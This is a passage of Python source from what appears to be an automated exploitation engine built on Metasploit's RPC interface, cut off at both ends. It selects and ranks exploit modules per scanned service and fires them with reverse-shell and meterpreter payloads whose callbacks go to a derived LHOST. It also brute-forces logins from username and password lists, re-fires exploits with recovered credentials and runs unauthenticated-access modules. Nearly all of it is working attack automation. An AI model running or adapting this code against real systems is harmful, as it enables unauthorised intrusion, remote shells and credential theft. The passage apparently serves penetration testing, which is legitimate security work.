                    continue
                if _protocol_conflict(full, service):
                    logger.debug("  skip %s (protocol vs service '%s')",
                                 full, service.name)
                    continue
                if self._version_mismatch(full, service):
                    logger.debug("  skip %s (module CVEs not in %s %s)",
                                 full, service.product, service.version)
                    continue
                if not self._platform_ok(full, host_os):
                    logger.debug("  skip %s (platform vs host '%s')",
                                 full, host_os)
                    continue
                logger.debug("  accept %s rank=%s via service '%s'",
                             full, entry.get("rank"), name_term)
                by_module[full] = (entry, "", 0.0)
        # Prefer exploits over auxiliary for the same service, always. An auxiliary
        # scanner may merely detect what an exploit module can actually leverage
        # (java_rmi_server is the classic case: the scanner reports class-loader
        # enabled, the exploit lands a session). Sort by module type first so every
        # exploit is attempted before any auxiliary, then by MSF rank within type.
        # Auxiliary is still kept as a fallback for services with no exploit module
        # and for the genuine unauthenticated-access modules that have no exploit
        # equivalent (anonymous FTP, unauthenticated Redis, null-session SMB).
        def _order_key(t):
            entry = t[0]
            is_exploit = not entry.get("fullname", "").startswith("auxiliary/")
            return (0 if is_exploit else 1, -_rank_value(entry.get("rank")))

        ranked = sorted(by_module.values(), key=_order_key)
        ranked = ranked[: self.cfg.candidates_per_service]
        out = []
        for entry, cve_id, _cvss in ranked:
            full = entry.get("fullname", "")
            src = "auxiliary" if full.startswith("auxiliary/") else "msf"
            out.append(Candidate(
                module=full, cve_id=cve_id,
                rank=_rank_name(entry.get("rank")), port=service.port,
                source=src))
        if out:
            logger.info("search %s:%s cves=%d -> %d candidate(s): %s",
                        label, service.port, len(service.cves), len(out),
                        ", ".join(c.module for c in out))
        else:
            logger.info("search %s:%s cves=%d -> 0 fireable modules "
                        "(rank floor %d%s)", label, service.port,
                        len(service.cves), self.cfg.rank_floor,
                        f", host '{host_os}'" if host_os else "")
        return out

    # -- check (console path) --

    def _console_run(self, console, cmd, timeout):
        try:
            console.read()  # clear buffer
        except Exception:
            pass
        console.write(cmd)
        data = ""
        start = time.time()
        while True:
            time.sleep(0.5)
            try:
                data += console.read().get("data", "")
            except Exception:
                break
            busy = False
            try:
                busy = bool(console.is_busy())
            except Exception:
                busy = False
            if not busy and data.strip():
                break
            if time.time() - start > timeout:
                break
        return data

    def fire(self, candidate, host, rhost, port, credential=None, abort=None):
        """Detonate the module against rhost. Returns (session, status, detail) with
        the status vocabulary of _fire_once (session, no_session, blocked, error,
        deferred, rejected). A module whose transport cannot reach the identified
        service is rejected here, before any payload is chosen.
        The best reverse payload is tried first (shells before meterpreter, per
        _select_payloads). A Great or Excellent rank module that fires cleanly but
        never calls back is retried once with the next compatible payload, since a
        clean no_session on a high-rank exploit is usually a payload-reliability miss
        rather than target resistance (the java_rmi_server shell-vs-meterpreter case).
        Lower-rank and speculative candidates get a single attempt, so a dead host
        does not double the fire phase. Each attempt owns its own LPORT and handler
        job; the loop stops on the first non-no_session result. abort, when given,
        is checked before each payload retry; True ends the loop so no further
        payload is sent (the caller's stop-at-first-session gate)."""
        try:
            modref = _strip_type(candidate.module)
            exploit = self._client.modules.use("exploit", modref)
            tgt_platform = self._align_target(exploit, candidate.module, host)
            payloads = _select_payloads(exploit, candidate.module, host,
                                        platform=tgt_platform)
        except Exception as e:
            logger.warning("fire error %s on %s: %s", candidate.module, rhost, e)
            return None, "error", f"fire error: {e}"
        if not payloads:
            return self._blocked(candidate, rhost, "no compatible payload")
        mismatch = _transport_mismatch(self._default_rport(exploit), host, port)
        if mismatch:
            return self._rejected(candidate, rhost, mismatch)
        # Second payload only for Great/Excellent (rank value >= 500); the loop below
        # advances only on a clean no_session, so a blocked or error stops it at once.
        cap = 2 if _rank_value(candidate.rank) >= 500 else 1
        result = (None, "no_session", "fired, no session within timeout")
        for i, payload_name in enumerate(payloads[:cap]):
            if i and abort is not None and abort():
                break
            result = self._fire_once(exploit, candidate, host, rhost, port,
                                     payload_name, credential)
            if result[1] != "no_session":
                break
        return result

    def _fire_once(self, exploit, candidate, host, rhost, port, payload_name,
                   credential=None):
        """One payload attempt against an already-prepared (used and target-aligned)
        exploit module. Returns (session, status, detail). status is one of:
          session    - a session opened
          no_session - the module fired (execute was accepted) but nothing called
                       back within the timeout. This is the only clean negative.
          blocked    - no fair attempt was made: an option we needed was unset or
                       rejected, no derivable LHOST, the LPORT pool was empty, or MSF
                       refused to run the module.
          error      - an exception was raised during the attempt.
        Only no_session means the target got a real attempt and did not yield.
        blocked and error flag a tooling gap to review. deferred means the module
        needs a login the run has not recovered yet and is the re-fire phase's
        queue. rejected means the module could not match this target and was never
        fired. No real flaw is buried under a generic failure. This attempt owns its LPORT and handler
        job, both freed in teardown, which leaves any session intact."""
        lport = self._lport_acquire()
        if lport is None:
            return self._blocked(candidate, rhost, "LPORT pool exhausted")
        job_id = None
        try:
            payload = self._client.modules.use("payload", payload_name)
            lhost = self.cfg.lhost or _lhost_for(rhost)
            if not lhost:
                return self._blocked(candidate, rhost, "could not derive LHOST")
            # Set everything we can derive, recording any set the module rejected
            # rather than swallowing it. RHOSTS/RHOST and RPORT go on the exploit;
            # LHOST/LPORT go on the payload and ride into the exploit on the merge
            # at execute time.
            fails = _apply_options(exploit, [("RHOSTS", rhost), ("RHOST", rhost)])
            if port:
                fails += _apply_options(exploit, [("RPORT", int(port))])
            if credential is not None:
                # Second-pass re-fire with a credential the run recovered. Set the
                # module's declared USERNAME/PASSWORD from it; the password is set
                # even when empty, since an unset (nil) password is not the same as
                # an explicit empty string and blocks the empty-password login. If
                # the module declares no credential option, the credential cannot
                # help, so block rather than waste an execute.
                cred_sets = []
                for opt in set(exploit.options):
                    if _is_user_opt(opt) and credential.username:
                        cred_sets.append((opt, credential.username))
                    elif _is_pass_opt(opt):
                        cred_sets.append((opt, credential.password))
                if not cred_sets:
                    return self._blocked(
                        candidate, rhost,
                        "module declares no credential option to reuse")
                fails += _apply_options(exploit, cred_sets)
            fails += _apply_options(payload, [("LHOST", lhost),
                                              ("LPORT", int(lport))])
            # HTTP class/stage-delivery exploits (java_rmi_server, web_delivery and
            # kin) serve the payload from the module's own HttpServer; the target
            # fetches it from SRVHOST, a separate leg from the LHOST callback. MSF
            # auto-picks SRVHOST when it is left unset, which resolves to the wrong
            # interface on a multi-homed or WSL-mirrored host, so the class never
            # arrives and the exploit returns a clean no_session on every payload.
            # Pin SRVHOST to the same reachable address the callback already uses.
            # Gated on the module declaring it, so non-HTTP exploits are untouched.
            if "SRVHOST" in exploit.options:
                fails += _apply_options(exploit, [("SRVHOST", lhost)])
            # Required exploit options with no default that are still unset, minus
            # whatever the payload merge will supply. Anything outstanding is
            # module-specific (creds, a target URI with no default, and so on) we
            # will not guess. A rejected set above counts too: that value did not
            # take. Either way we cannot make a fair attempt, so block with the
            # exact reason instead of firing blind into MSF option validation.
            supplied = set(payload.runoptions)
            outstanding = [o for o in exploit.missing_required
                           if o not in supplied]
            if outstanding:
                # Advanced options are filled with the module's own default by MSF
                # at execute time (msfrpc lists them missing with no readable
                # default), so they never block; execute is the real gate.
                advanced = self._advanced_options(exploit)
                pending = [o for o in outstanding if o not in advanced]
                cred_pending = [o for o in pending
                                if _is_user_opt(o) or _is_pass_opt(o)]
                if cred_pending and credential is None:
                    # Pass one, and the module cannot run without a login. A
                    # guessed value here fails the attempt and marks the candidate
                    # fired, which takes it out of the re-fire phase that exists to
                    # give it a recovered credential. Defer it instead.
                    return self._deferred(candidate, rhost, cred_pending)
                if credential is not None:
                    # Re-fire. The recovered credential is already on the module's
                    # declared options; this fills any further required credential
                    # option the module names under a different key.
                    fails += self._satisfy_outstanding(exploit, outstanding)
                    supplied = set(payload.runoptions)
                outstanding = [o for o in exploit.missing_required
                               if o not in supplied and o not in advanced]
            if outstanding or fails:
                parts = []
                if outstanding:
                    parts.append("unset required: "
                                 + ", ".join(sorted(outstanding)))
                if fails:
                    parts.append("rejected: " + ", ".join(
                        f"{k}={v!r} ({why})" for k, v, why in fails))
                return self._blocked(candidate, rhost, "; ".join(parts))
            self._activity("fire", f"execute {candidate.module} "
                                   f"payload={payload_name} LHOST={lhost} "
                                   f"LPORT={lport} @ {rhost}")
            logger.info("fire %s @ %s:%s payload=%s LHOST=%s LPORT=%s%s",
                        candidate.module, rhost, port, payload_name, lhost, lport,
                        f" cred={credential.username}" if credential else "")
            # snapshot sessions present before we fire so the matcher can tell a
            # session THIS fire opened from one already running (concurrent fires).
            try:
                before_sids = set(self._client.sessions.list.keys())
            except Exception:
                before_sids = set()
            result = exploit.execute(payload=payload)
            if not isinstance(result, dict) or not result.get("uuid"):
                err = ""
                if isinstance(result, dict):
                    err = (result.get("error_message")
                           or result.get("error_string") or "")
                # No uuid means MSF never started the module: a setup or validation
                # problem, not the target resisting. Block so it gets reviewed
                # instead of being filed as a clean miss.
                return self._blocked(candidate, rhost,
                                     err or "execute returned no uuid")
            uuid = result.get("uuid")
            job_id = result.get("job_id")
            matched = self._await_session(uuid, self.cfg.exploit_timeout,
                                          rhost=rhost, lport=lport,
                                          before=before_sids,
                                          module=candidate.module)
            if matched is None:
                logger.info("fire %s @ %s -> no session (%s)", candidate.module,
                            rhost, payload_name)
                return None, "no_session", "fired, no session within timeout"
            sid, sdict = matched
            logger.info("fire %s @ %s -> SESSION %s opened", candidate.module,
                        rhost, sid)
            session = Session(
                session_id=str(sid), module=candidate.module,
                payload=payload_name, port=candidate.port,
                info=str(sdict.get("info") or sdict.get("desc") or ""))
            return session, "session", f"session {sid} ({payload_name})"
        except Exception as e:
            logger.warning("fire error %s on %s: %s", candidate.module, rhost, e)
            return None, "error", f"fire error: {e}"
        finally:
            if job_id is not None:
                try:
                    self._client.jobs.stop(str(job_id))
                except Exception:
                    pass
            self._lport_release(lport)

    def retest_fire(self, module, rhost, port, payload_name):
        """Re-fire one known module at one host and port with the payload the run
        recorded, to confirm on demand whether the exploit still lands. This is the
        console's per-finding retest path: it forces the recorded payload rather than
        re-selecting, so no host OS is needed, and it terminates any session it opens,
        proving the access is still there without keeping it. Returns (status, detail):
        'session' the exploit still lands, 'no_session' it no longer does, 'blocked' or
        'error' a tooling gap. Reuses the same option-setting, LHOST/LPORT derivation,
        execute, and session matching the run's fire uses; fire() is untouched."""
        lport = self._lport_acquire()
        if lport is None:
            return "blocked", "LPORT pool exhausted"
        job_id = None
        try:
            exploit = self._client.modules.use("exploit", _strip_type(module))
            payload = self._client.modules.use("payload", payload_name)
            lhost = self.cfg.lhost or _lhost_for(rhost)
            if not lhost:
                return "blocked", "could not derive LHOST"
            fails = _apply_options(exploit, [("RHOSTS", rhost), ("RHOST", rhost)])
            if port:
                fails += _apply_options(exploit, [("RPORT", int(port))])
            fails += _apply_options(payload, [("LHOST", lhost),
                                              ("LPORT", int(lport))])
            # HTTP class/stage-delivery exploits (java_rmi_server, web_delivery and
            # kin) serve the payload from the module's own HttpServer; the target
            # fetches it from SRVHOST, a separate leg from the LHOST callback. MSF
            # auto-picks SRVHOST when it is left unset, which resolves to the wrong
            # interface on a multi-homed or WSL-mirrored host, so the class never
            # arrives and the exploit returns a clean no_session on every payload.
            # Pin SRVHOST to the same reachable address the callback already uses.
            # Gated on the module declaring it, so non-HTTP exploits are untouched.
            if "SRVHOST" in exploit.options:
                fails += _apply_options(exploit, [("SRVHOST", lhost)])
            supplied = set(payload.runoptions)
            outstanding = [o for o in exploit.missing_required
                           if o not in supplied]
            if outstanding:
                fails += self._satisfy_outstanding(exploit, outstanding)
                supplied = set(payload.runoptions)
                advanced = self._advanced_options(exploit)
                outstanding = [o for o in exploit.missing_required
                               if o not in supplied and o not in advanced]
            if outstanding or fails:
                parts = []
                if outstanding:
                    parts.append("unset required: "
                                 + ", ".join(sorted(outstanding)))
                if fails:
                    parts.append("rejected: " + ", ".join(
                        f"{k}={v!r} ({why})" for k, v, why in fails))
                return "blocked", "; ".join(parts)
            logger.info("retest %s @ %s:%s payload=%s LHOST=%s LPORT=%s",
                        module, rhost, port, payload_name, lhost, lport)
            try:
                before_sids = set(self._client.sessions.list.keys())
            except Exception:
                before_sids = set()
            result = exploit.execute(payload=payload)
            if not isinstance(result, dict) or not result.get("uuid"):
                err = ""
                if isinstance(result, dict):
                    err = (result.get("error_message")
                           or result.get("error_string") or "")
                return "blocked", err or "execute returned no uuid"
            job_id = result.get("job_id")
            matched = self._await_session(result.get("uuid"),
                                          self.cfg.exploit_timeout, rhost=rhost,
                                          lport=lport, before=before_sids,
                                          module=module)
            if matched is None:
                logger.info("retest %s @ %s -> no session", module, rhost)
                return "no_session", "fired, no session within timeout"
            sid, _sdict = matched
            logger.info("retest %s @ %s -> SESSION %s opened, closing", module,
                        rhost, sid)
            # prove, don't persist: tear down the session the retest opened
            try:
                self.session_stop(sid)
            except Exception:
                pass
            return "session", f"session opened and closed ({payload_name})"
        except Exception as e:
            logger.warning("retest error %s on %s: %s", module, rhost, e)
            return "error", f"retest error: {e}"
        finally:
            if job_id is not None:
                try:
                    self._client.jobs.stop(str(job_id))
                except Exception:
                    pass
            self._lport_release(lport)

    def _align_target(self, exploit, full_module, host):
        """Pick the module target that matches the host OS and set it, so the payload
        chosen next agrees with the target and MSF accepts the execute. A multi-target
        exploit defaults to its first target, which can be a different OS than the host
        (exploit/multi/mysql/mysql_udf_payload defaults to Windows); firing a host-OS
        payload against that default target is what returns no uuid. Returns the
        payload platform implied by the selected target, or None to fall back to the
        path/host derivation. Never raises; on any RPC problem the module stays on its
        default target and payload selection falls back."""
        host_family = _platform_from_host(host)
        mtype, _, ref = (full_module or "").partition("/")
        if not ref:
            mtype, ref = "exploit", _strip_type(full_module)
        try:
            info = self._client.call("module.info", [mtype, ref])
            raw = info.get("targets") if isinstance(info, dict) else None
        except Exception as e:
            logger.debug("could not read targets for %s: %s", full_module, e)
            return None
        if not isinstance(raw, dict):
            return None
        targets = {}
        for k, v in raw.items():
            try:
                targets[int(k)] = v
            except (TypeError, ValueError):
                continue
        chosen = _choose_target(targets, host_family)
        if chosen is not None:
            try:
                # e.target persists to self._target and execute() serializes
                # it as runopts['TARGET']; the ['TARGET'] datastore key is
                # rejected as an invalid option, so use the attribute.
                exploit.target = chosen
                logger.info("set target %d (%s) on %s for host '%s'",
                            chosen, targets.get(chosen), full_module, host_family)
            except Exception as e:
                logger.debug("could not set target %d on %s: %s",
                             chosen, full_module, e)
                chosen = None
        idx = chosen if chosen is not None else 0
        return _platform_from_target(targets.get(idx, ""))

    def _blocked(self, candidate, rhost, detail):
        """Log a blocked fire at WARNING and return the blocked tuple. A blocked
        fire is a tooling gap, not a clean negative, so it is always loud."""
        logger.warning("fire blocked %s @ %s: %s",
                       candidate.module, rhost, detail)
        self._activity("fire", f"blocked {candidate.module}: {detail}")
        return None, "blocked", detail

    def _deferred(self, candidate, rhost, opts):
        """Log and return the deferred tuple. The module requires a login the run
        has not recovered, so it is not fired now. Filling the option with a guess
        would burn the exploit timeout and, worse, mark the candidate fired so the
        re-fire phase skips it once a real credential exists."""
        detail = "needs credential: " + ", ".join(sorted(opts))
        logger.info("fire deferred %s @ %s: %s", candidate.module, rhost, detail)
        self._activity("fire", f"deferred {candidate.module}: {detail}")
        return None, FIRE_DEFERRED, detail

    def _rejected(self, candidate, rhost, detail):
        """Log and return the rejected tuple. The module cannot match this target,
        so no payload is sent. Recorded rather than dropped so the selection gap
        stays visible instead of silently vanishing from the run."""
        logger.info("fire rejected %s @ %s: %s", candidate.module, rhost, detail)
        self._activity("fire", f"rejected {candidate.module}: {detail}")
        return None, FIRE_REJECTED, detail

    def _satisfy_outstanding(self, exploit, outstanding):
        """Fill required credential options the module left unset, so a module that
        only needs a login gets a fair attempt instead of a block. USERNAME-type
        options take cfg.cred_user (the seclists username list top entry, resolved
        once per run) and PASSWORD-type options take cfg.cred_pass, each with a
        built-in fallback. Non-credential options are left outstanding. Returns any
        sets the module rejected."""
        fails = []
        for opt in outstanding:
            if _is_user_opt(opt):
                val = self.cfg.cred_user or _BUILTIN_USERS[0]
            elif _is_pass_opt(opt):
                val = self.cfg.cred_pass or _BUILTIN_PASSWORDS[1]
            else:
                continue
            logger.debug("filling required %s=%r on %s", opt, val,
                         exploit.modulename)
            fails += _apply_options(exploit, [(opt, val)])
        return fails

    def _default_rport(self, exploit):
        """The module's own default RPORT as an int, or None when it declares none
        or the lookup fails. Read from module.options, the same source
        _advanced_options uses. None degrades the transport gate to allowing the
        fire, so a lookup problem never rejects a candidate."""
        try:
            mtype = getattr(exploit, "moduletype", "") or "exploit"
            ref = exploit.modulename or ""
            if ref.startswith(mtype + "/"):
                ref = ref[len(mtype) + 1:]
            raw = self._client.call("module.options", [mtype, ref])
        except Exception as e:
            logger.debug("rport-default lookup failed for %s: %s",
                         getattr(exploit, "modulename", "?"), e)
            return None
        if not isinstance(raw, dict):
            return None
        meta = raw.get("RPORT")
        if not isinstance(meta, dict):
            return None
        try:
            return int(meta.get("default"))
        except (TypeError, ValueError):
            return None

    def _advanced_options(self, exploit):
        """The set of ADVANCED option names for a module, from module.options. msf
        applies an advanced option's own default at execute time (the console 'run'
        does this for CheckModule and its kin), but msfrpc lists it in
        missing_required with no readable default, so the fire path must not block on
        it. Never raises; returns an empty set on any lookup failure, which degrades
        to the stricter block."""
        try:
            mtype = getattr(exploit, "moduletype", "") or "exploit"
            ref = exploit.modulename or ""
            if ref.startswith(mtype + "/"):
                ref = ref[len(mtype) + 1:]
            raw = self._client.call("module.options", [mtype, ref])
        except Exception as e:
            logger.debug("advanced-option lookup failed for %s: %s",
                         getattr(exploit, "modulename", "?"), e)
            return set()
        if not isinstance(raw, dict):
            return set()
        return {name for name, meta in raw.items()
                if isinstance(meta, dict) and meta.get("advanced")}

    def _await_session(self, uuid, timeout, rhost=None, lport=None, before=None,
                       module=None):
        """Wait for the session THIS fire opened, correlating in order of certainty.
        MSF records the opening module on the session as via_exploit and the exploit
        uuid on meterpreter sessions; a command-shell reverse payload carries
        via_exploit but no uuid. So: (1) a session NEW since this fire whose
        via_exploit is the module we fired and whose target is rhost -- exact and
        unforgeable, this is what disambiguates concurrent fires and stops one
        session being claimed by several modules; (2) exact exploit_uuid; (3) a new
        session to rhost on the handler LPORT we assigned. There is deliberately no
        host-only tier: matching any new session to the host let every concurrent
        fire claim the same session and credited modules that opened nothing.
        Returns (sid, sdict) or None."""
        before = before or set()
        want_lport = str(lport) if lport is not None else None
        want_mod = _strip_type(module) if module else None
        start = time.time()
        while time.time() - start < timeout:
            try:
                sessions = self._client.sessions.list
            except Exception:
                sessions = {}
            uuid_hit = None
            lport_hit = None
            for sid, sdict in sessions.items():
                if sid in before:
                    continue
                if not _session_targets_host(sdict, rhost):
                    continue
                # (1) exact opening module -- the authoritative correlation
                if want_mod and _strip_type(sdict.get("via_exploit") or "") == want_mod:
                    return sid, sdict
                if uuid and sdict.get("exploit_uuid") == uuid and uuid_hit is None:
                    uuid_hit = (sid, sdict)
                if want_lport and _session_lport(sdict) == want_lport \
                        and lport_hit is None:
                    lport_hit = (sid, sdict)
            if uuid_hit is not None:
                return uuid_hit
            if lport_hit is not None:
                return lport_hit
            time.sleep(1.0)
        return None

    # -- LPORT pool --

    def _lport_acquire(self, timeout=30):
        try:
            return self._lport_pool.get(timeout=timeout)
        except queue.Empty:
            return None

    def _lport_release(self, port):
        if port is not None:
            self._lport_pool.put(port)

    # -- brute (console path) --

    def brute_service(self, service, login_module, rhost, port,
                      user_file, pass_file):
        """Run an MSF login scanner against one service on a fresh isolated
        console. STOP_ON_SUCCESS so it takes the first valid pair and stops;
        CreateSession so a session-capable service (ssh/telnet/ftp) opens a real
        session that flows into the run alongside exploit sessions. Returns
        (list[Credential], list[Session]) parsed from the console output. Options
        the module does not declare (USER_FILE on password-only services like vnc
        or redis, CreateSession on db logins) are simply ignored by the module."""
        self._activity("msf", f"brute {login_module} @ {rhost}:{port}")
        cid = None
        try:
            console = self._client.consoles.console()
            cid = console.cid
            lines = [f"use {login_module}", f"set RHOSTS {rhost}"]
            if port:
                lines.append(f"set RPORT {int(port)}")
            lines += [
                f"set USER_FILE {user_file}",
                f"set PASS_FILE {pass_file}",
                "set STOP_ON_SUCCESS true",
                "set CreateSession true",
                "set BLANK_PASSWORDS true",
                "set USER_AS_PASS true",
                "set VERBOSE false",
                f"set THREADS {int(self.cfg.brute_threads)}",
                "run",
            ]
            data = self._console_run(console, "\n".join(lines) + "\n",
                                     self.cfg.brute_timeout)
            creds = _parse_brute_creds(data, service, port, login_module)
            sessions = self._brute_sessions_for(login_module, rhost, creds, port)
            logger.info("brute %s @ %s:%s -> %d credential(s), %d session(s)",
                        login_module, rhost, port, len(creds), len(sessions))
            return creds, sessions
        except Exception as e:
            logger.warning("brute error %s on %s: %s", login_module, rhost, e)
            return [], []
        finally:
            if cid is not None:
                try:
                    self._client.consoles.destroy(cid)
                except Exception:
                    pass

    def brute_service_seeded(self, service, login_module, rhost, port,
                             username, password):
        """Prove access with one already-recovered credential by logging in. No
        guessing: USERNAME and PASSWORD are the exact recovered pair, BLANK_PASSWORDS
        and USER_AS_PASS off, THREADS 1, so this is a single authentication attempt
        that completes in seconds. CreateSession true so a service that opens a
        session (ssh, telnet, the db and smb logins) does, kept via
        BRUTE_OPENER_SESSION_TYPES. A service that authenticates without a session
        (ftp has no session type in msf) still proves access, returned as a proof
        line. An empty password is expressed as BLANK_PASSWORDS with PASSWORD unset.
        Returns (list[Session], proof) where proof is the module's success line when
        the login was verified without opening a session, else "". The credential
        is already on record from the discovery phase, so it is not re-added here."""
        self._activity("msf", f"seeded login {login_module} @ {rhost}:{port}")
        cid = None
        try:
            console = self._client.consoles.console()
            cid = console.cid
            lines = [f"use {login_module}", f"set RHOSTS {rhost}"]
            if port:
                lines.append(f"set RPORT {int(port)}")
            lines.append(f"set USERNAME {username}")
            if password:
                lines += ["set BLANK_PASSWORDS false", f"set PASSWORD {password}"]
            else:
                lines.append("set BLANK_PASSWORDS true")
            lines += [
                "set USER_AS_PASS false",
                "set STOP_ON_SUCCESS true",
                "set CreateSession true",
                "set VERBOSE false",
                "set THREADS 1",
                "run",
            ]
            data = self._console_run(console, "\n".join(lines) + "\n",
                                     self.cfg.brute_timeout)
            creds = _parse_brute_creds(data, service, port, login_module)
            if not creds:
                creds = [Credential(service=service or "", port=int(port or 0),
                                    username=username, password=password or "",
                                    module=login_module)]
            sessions = self._brute_sessions_for(
                login_module, rhost, creds, port,
                keep_types=BRUTE_OPENER_SESSION_TYPES)
            # No session (e.g. ftp): the login still proves access if the module
            # reported success. Report it as a proof line for an access finding.
            proof = "" if sessions else _login_proof(data)
            logger.info("seeded login %s @ %s:%s -> %d session(s)%s",
                        login_module, rhost, port, len(sessions),
                        " verified" if (proof and not sessions) else "")
            return sessions, proof
        except Exception as e:
            logger.warning("seeded login error %s on %s: %s",
                           login_module, rhost, e)
            return [], ""
        finally:
            if cid is not None:
                try:
                    self._client.consoles.destroy(cid)
                except Exception:
                    pass

    def _brute_sessions_for(self, login_module, rhost, creds, port=0,
                            keep_types=None):
        """Sessions this login scanner opened on rhost, read from the session list
        by (via_exploit, host) rather than scraped from console output. MSF
        broadcasts the 'session N opened' event to every console reading at once,
        so with a wide brute pool output scraping counts other modules' sessions;
        the session list attributes each session to the module and host that
        created it. Brute targets are deduped per (host, module), so this pair is
        unique to this call. Only session types in keep_types are kept (defaults to
        EXEC_SESSION_TYPES for the discovery brute); a protocol-client session
        (smb_login's smb session, the db logins) is the credential already parsed
        from the console output and is not a compromise, so it is dropped here and
        its credential stays unlinked. The seeded opener passes a wider keep_types
        so the ssh/ftp/telnet session it opens is retained. Found credentials are
        linked to the kept sessions in id order (a login scanner only opens a
        session on success)."""
        keep = keep_types or EXEC_SESSION_TYPES
        try:
            live = self._client.sessions.list or {}
        except Exception:
            return []
        matched = []
        for sid, meta in live.items():
            if meta.get("via_exploit") != login_module:
                continue
            host = (meta.get("session_host") or meta.get("target_host")
                    or _peer_host(meta.get("tunnel_peer", "")))
            if host != rhost:
                continue
            stype = str(meta.get("type", "")).strip().lower()
            if stype not in keep:
                logger.info("brute %s @ %s:%s opened a '%s' session; recording the "
                            "credential only, not a session",
                            login_module, rhost, port, stype or "unknown")
                continue
            matched.append(str(sid))
        matched.sort(key=lambda s: int(s) if s.isdigit() else 0)
        sessions = []
        for i, sid in enumerate(matched):
            cred = creds[i] if i < len(creds) else None
            if cred is not None:
                cred.session_id = sid
            info = f"{cred.username}:{cred.password}" if cred else ""
            sessions.append(Session(session_id=sid, module=login_module,
                                    payload="", port=port, info=info))
        return sessions


    def unauth_candidates_for_service(self, service):
        """Curated unauthenticated and misconfiguration auxiliary modules for this
        service, as Candidates (source 'unauth'). Independent of CVE and product
        search; these prove access with no credentials and no exploit."""
        mods = unauth_modules_for(service.name, service.port)
        return [Candidate(module=m, cve_id="", rank="", port=service.port,
                          source="unauth") for m in mods]

    def run_auxiliary(self, candidate, rhost, port, service_name=""):
        """Run an auxiliary or unauth module against rhost and read MSF's own
        success convention: lines prefixed [+] are positive findings. Each becomes
        an Access record carrying that proof line, so a null SMB session, an
        anonymous FTP listing, or an unauthenticated Redis is captured as proven
        impact rather than a maybe. RHOSTS/RPORT are set and any remaining required
        credential-style options are filled the same way fire does; module-specific
        options are left to the module's defaults. Never raises; a tooling problem
        yields no access. Returns (list[Access], detail)."""
        self._activity("aux", f"run {candidate.module} @ {rhost}:{port}")
        cid = None
        try:
            console = self._client.consoles.console()
            cid = console.cid
            lines = [f"use {candidate.module}", f"set RHOSTS {rhost}"]
            if port:
                lines.append(f"set RPORT {int(port)}")
            lines.append("run")
            data = self._console_run(console, "\n".join(lines) + "\n",
                                     self.cfg.aux_timeout)
            hits = []
            for raw in data.splitlines():
                ln = _ANSI.sub("", raw).strip()
                if not ln.startswith("[+]"):
                    continue
                proof = ln[3:].strip()[:200]
                if proof and proof not in hits:
                    hits.append(proof)
            # one module run against one port is one finding however many [+] lines
            # it printed; the lines are its proof, capped so a chatty module cannot
            # turn one observation into hundreds of findings
            access = []
            if hits:
                proof = "\n".join(hits[:_AUX_PROOF_LINES])
                if len(hits) > _AUX_PROOF_LINES:
                    proof += f"\n... {len(hits) - _AUX_PROOF_LINES} more line(s)"
                access.append(Access(
                    service=service_name or "", port=int(port) if port else 0,
                    module=candidate.module, proof=proof))
            detail = (f"1 positive finding ({len(hits)} line(s))" if hits
                      else "no access")
            logger.info("aux %s @ %s:%s -> %s", candidate.module, rhost, port,
                        detail)
            return access, detail
        except Exception as e:
            logger.warning("aux error %s on %s: %s", candidate.module, rhost, e)
            return [], f"aux error: {e}"
        finally:
            if cid is not None:
                try:
                    self._client.consoles.destroy(cid)
                except Exception:
                    pass



def _transport_mismatch(default_rport, host, port):
    """A one-line reason this module cannot speak to this port, or "". Rejection
    needs two independent facts to agree: the module's OWN default RPORT is an
    HTTP port, and nmap identified the target port as a service known not to
    speak HTTP. Both are read, neither is inferred from option names, so a module
    that merely stages its payload over HTTP is never rejected. Silent (returns
    "") on a missing default, an unidentified service, or any service not on the
    explicit non-HTTP list, so only a provable mismatch is ever rejected."""
    if default_rport not in _HTTP_DEFAULT_PORTS:
        return ""
    svc = next((s for s in getattr(host, "services", ()) or ()
                if s.port == port), None)
    name = (getattr(svc, "name", "") or "").strip().lower()
    if name not in _NON_HTTP_SERVICES:
        return ""
    return (f"module targets HTTP (its own RPORT default is {default_rport}) "
            f"but {port} is {name}")


# --- module helpers (no live server required) ------------------------------

def _rank_value(rank):
    if isinstance(rank, bool):
        return 0
    if isinstance(rank, (int, float)):
        return int(rank)
    if isinstance(rank, str):
        r = rank.strip().lower()
        if r.isdigit():
            return int(r)
        return _RANK_VALUES.get(r, 0)
    return 0


def _rank_name(rank):
    if isinstance(rank, bool):
        return "unknown"
    if isinstance(rank, (int, float)):
        return _RANK_NAMES.get(int(rank), str(int(rank)))
    if isinstance(rank, str):
        r = rank.strip().lower()
        if r.isdigit():
            return _RANK_NAMES.get(int(r), r)
        return r
    return "unknown"


def _strip_type(full):
    parts = full.split("/", 1)
    if parts[0] in _MODULE_TYPES and len(parts) > 1:
        return parts[1]
    return full


def _platform_from_module(full):
    parts = full.split("/")
    if len(parts) >= 2 and parts[1] in _PLATFORMS:
        seg = parts[1]
        return None if seg == "multi" else seg
    return None


def _platform_from_target(name):
    """Payload platform implied by a module TARGET name, or None when the name
    carries none (Automatic/Generic with no language). "command"/"unix" is tested
    before "linux" so a "Linux/Unix Command" target resolves to the unix command
    family rather than native linux shellcode."""
    n = (name or "").lower()
    if not n:
        return None
    if "command" in n or "unix" in n:
        return "unix"
    if "java" in n:
        return "java"
    if "php" in n:
        return "php"
    if "python" in n:
        return "python"
    if "win" in n:
        return "windows"
    if "linux" in n:
        return "linux"
    if "osx" in n or "mac os" in n or "mac_os" in n:
        return "osx"
    return None


def _choose_target(targets, host_family):
    """Index of the module target to fire against a host of host_family, or None to
    keep the module default. targets is {index: name}. The default is kept when its
    platform is host-agnostic (Java, a command shell, Automatic) or already compatible
    with the host; only when the default is a specific OS that does NOT match the host
    (a Windows default against a Linux host) is it switched to the first target whose
    platform does match, so payload and target agree and MSF accepts the execute."""
    if not targets:
        return None
    default_plat = _platform_from_target(targets.get(0, ""))
    if default_plat is None or _family_compatible(default_plat, host_family):
        return None
    for idx in sorted(targets):
        p = _platform_from_target(targets[idx])
        if p and p not in _AGNOSTIC_PLATFORMS and _family_compatible(p, host_family):
            return idx
    return None


def _platform_from_host(host):
    text = f"{getattr(host, 'os_match', '')}".lower()
    if not text:
        return None
    if "windows" in text:
        return "windows"
    if "linux" in text:
        return "linux"
    if "mac os" in text or "osx" in text or "darwin" in text:
        return "osx"
    if any(x in text for x in ("unix", "bsd", "solaris", "aix")):
        return "unix"
    return None


def _is_x64(host):
    arch = f"{getattr(host, 'arch', '')}".lower()
    if arch in ("x64", "x86_64", "amd64", "64", "x86-64"):
        return True
